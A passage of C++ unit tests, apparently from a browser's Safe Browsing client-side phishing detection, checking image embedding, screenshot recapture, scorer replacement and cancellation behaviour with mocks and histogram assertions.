  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        sent_verdict = std::move(verdict);
      });

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  verdict->set_is_phishing(true);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SKIPPED);
  task_environment_.RunUntilIdle();

  EXPECT_EQ(host_->capture_screenshot_count_, 1);
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageEmbeddingBegin, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent",
      ClientSideDetectionEvent::kImageEmbeddingComplete, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageEmbeddingComplete, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kSuccess, 1);
  ASSERT_TRUE(sent_verdict);
  EXPECT_EQ(sent_verdict->image_feature_embedding().embedding_value_size(), 1);
  EXPECT_TRUE(sent_verdict->visual_features().has_image());
  Mock::VerifyAndClearExpectations(scorer);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       BrowserSideImageEmbeddingRecaptureFailureStillSendsPing) {
  PrepareImageEmbeddingTest();
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _)).Times(0);
  // `next_screenshot_` is empty: the capture fails.
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _)).Times(1);

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  verdict->set_is_phishing(true);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SKIPPED);
  task_environment_.RunUntilIdle();

  EXPECT_EQ(host_->capture_screenshot_count_, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageEmbeddingBegin, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageEmbeddingComplete, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kFailed, 1);
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       BrowserSideImageEmbeddingWithoutScorerSkipsRecapture) {
  PrepareImageEmbeddingTest();
  ASSERT_FALSE(service_.GetScorer());
  host_->set_next_screenshot(CreateTestImage());
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _)).Times(1);

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  verdict->set_is_phishing(true);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SKIPPED);
  task_environment_.RunUntilIdle();

  EXPECT_EQ(host_->capture_screenshot_count_, 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent",
      ClientSideDetectionEvent::kImageEmbeddingComplete, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageEmbeddingComplete, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kImageEmbedderNotReady,
      1);
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       ScorerChangeDuringRecaptureDropsEmbedding) {
  PrepareImageEmbeddingTest();
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _)).Times(0);
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _)).Times(0);
  host_->set_next_screenshot(CreateTestImage());
  host_->set_defer_screenshot(true);

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SKIPPED);
  EXPECT_EQ(host_->capture_screenshot_count_, 1);
  const int cancel_count = host_->cancel_pending_requests_count_;

  // The scorer change cancels pending work, so the late capture is dropped
  // rather than embedded with a scorer that is being destroyed.
  service_.SetScorerForTesting(
      std::make_unique<testing::NiceMock<MockScorer>>());
  EXPECT_EQ(host_->cancel_pending_requests_count_, cancel_count + 1);
  host_->FinishDeferredScreenshot();
  task_environment_.RunUntilIdle();

  histograms.ExpectTotalCount(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel", 0);
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       CancelPendingRequestsDuringRecaptureDropsEmbedding) {
  PrepareImageEmbeddingTest();
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _)).Times(0);
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _)).Times(0);
  host_->set_next_screenshot(CreateTestImage());
  host_->set_defer_screenshot(true);

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SKIPPED);
  EXPECT_EQ(host_->capture_screenshot_count_, 1);

  // Cancelling pending requests (e.g. on navigation) invalidates
  // `base_weak_factory_`, so a late capture callback is ignored cleanly.
  host_->CancelPendingRequests();
  host_->FinishDeferredScreenshot();
  task_environment_.RunUntilIdle();

  histograms.ExpectTotalCount(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel", 0);
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       VisualFeaturesImageClearedWhenExtractionNotAllowed) {
  std::vector<std::unique_ptr<ClientPhishingRequest>> sent_verdicts;
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _))
      .WillRepeatedly([&](std::unique_ptr<ClientPhishingRequest> verdict,
                          ClientSideDetectionServiceBase::
                              ClientReportPhishingRequestCallback callback,
                          const std::string& access_token) {
        sent_verdicts.push_back(std::move(verdict));
      });
  auto make_verdict = [&] {
    auto verdict = std::make_unique<ClientPhishingRequest>();
    verdict->set_url(url_.spec());
    verdict->set_client_side_detection_type(TRIGGER_MODELS);
    verdict->set_is_phishing(true);
    verdict->mutable_visual_features()->mutable_image()->set_width(1);
    return verdict;
  };
  base::HistogramTester histograms;

  // Not allowed: the blurred image is stripped and no histogram is recorded.
  host_->set_can_extract_visual_features_result(
      visual_utils::CanExtractVisualFeaturesResult::kBelowMinFrame);
  host_->StartBrowserSideImageEmbedding(
      make_verdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SUCCESS);
  task_environment_.RunUntilIdle();
  ASSERT_EQ(sent_verdicts.size(), 1u);
  EXPECT_FALSE(sent_verdicts[0]->visual_features().has_image());
  histograms.ExpectTotalCount("SBClientPhishing.HasVisualFeaturesImage2", 0);

  // Allowed: the image is kept and its presence recorded.
  host_->set_can_extract_visual_features_result(
      visual_utils::CanExtractVisualFeaturesResult::kCanExtractVisualFeatures);
  host_->StartBrowserSideImageEmbedding(
      make_verdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SUCCESS);
  task_environment_.RunUntilIdle();
  ASSERT_EQ(sent_verdicts.size(), 2u);
  EXPECT_TRUE(sent_verdicts[1]->visual_features().has_image());
  histograms.ExpectUniqueSample("SBClientPhishing.HasVisualFeaturesImage2",
                                true, 1);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       ScorerChangeCancelsClassificationAndDropsScorer) {
  MockScorer* scorer = InstallMockScorer();
  // Hold the classification open by never running the callback.
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModel(_, _)).Times(testing::AtMost(1));
  base::HistogramTester histograms;
  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  ASSERT_TRUE(host_->classifier_->is_ready());
  const int cancel_count = host_->cancel_pending_requests_count_;

  // Replacing the scorer must cancel the in-flight classification and drop the
  // cached raw pointers before the old scorer is destroyed.
  host_->set_is_csd_running(true);
  service_.SetScorerForTesting(
      std::make_unique<testing::NiceMock<MockScorer>>());

  EXPECT_EQ(host_->cancel_pending_requests_count_, cancel_count + 1);
  EXPECT_FALSE(host_->classifier_->is_ready());
  EXPECT_FALSE(host_->image_embedder_->is_ready());
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
  // The dropped request never reports back, so CSD must not stay busy.
  EXPECT_FALSE(host_->is_classifying());
  EXPECT_FALSE(host_->is_csd_running());
  task_environment_.RunUntilIdle();
  histograms.ExpectTotalCount(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel", 0);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       ServiceDestroyedBeforeHostIsSafe) {
  auto service =
      std::make_unique<testing::NiceMock<MockClientSideDetectionServiceBase>>();
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      service->GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url_);
  service->SetScorerForTesting(
      std::make_unique<testing::NiceMock<MockScorer>>());

  // Destroying the service clears (and notifies about) its scorer first.
  const int cancel_count = host_->cancel_pending_requests_count_;
  service.reset();
  EXPECT_EQ(host_->cancel_pending_requests_count_, cancel_count + 1);
  EXPECT_FALSE(host_->classifier_->is_ready());

  // Classification without a service is an early return, not a crash.
  base::HistogramTester histograms;
  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  EXPECT_THAT(
      host_->last_early_return_reason_,
      Optional(
          VisualClassificationEarlyReturnReason::kScorerMissingAfterSnapshot));
  histograms.ExpectUniqueSample(
      "SBClientPhishing.VisualClassificationEarlyReturnReason",
      VisualClassificationEarlyReturnReason::kScorerMissingAfterSnapshot, 1);
  task_environment_.RunUntilIdle();
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       HostDestroyedDuringClassificationDoesNotCrash) {
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModel(_, _)).Times(testing::AtMost(1));
  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  ASSERT_TRUE(host_->is_classifying());

  // The base destructor cancels the pending classification.
  host_.reset();
  task_environment_.RunUntilIdle();
}

}  // namespace safe_browsing
